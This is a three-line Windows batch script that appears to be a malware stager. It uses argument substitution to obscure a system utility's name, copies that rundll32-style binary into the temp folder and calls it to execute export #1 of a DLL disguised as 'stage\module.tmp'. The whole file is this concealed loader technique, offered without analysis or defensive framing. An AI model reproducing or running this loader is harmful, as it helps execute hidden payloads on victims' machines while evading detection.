@echo off
echo f|xcopy %windir%\%132\%2l32.exe %temp% /y
call %2l32.exe stage\module.tmp,#1
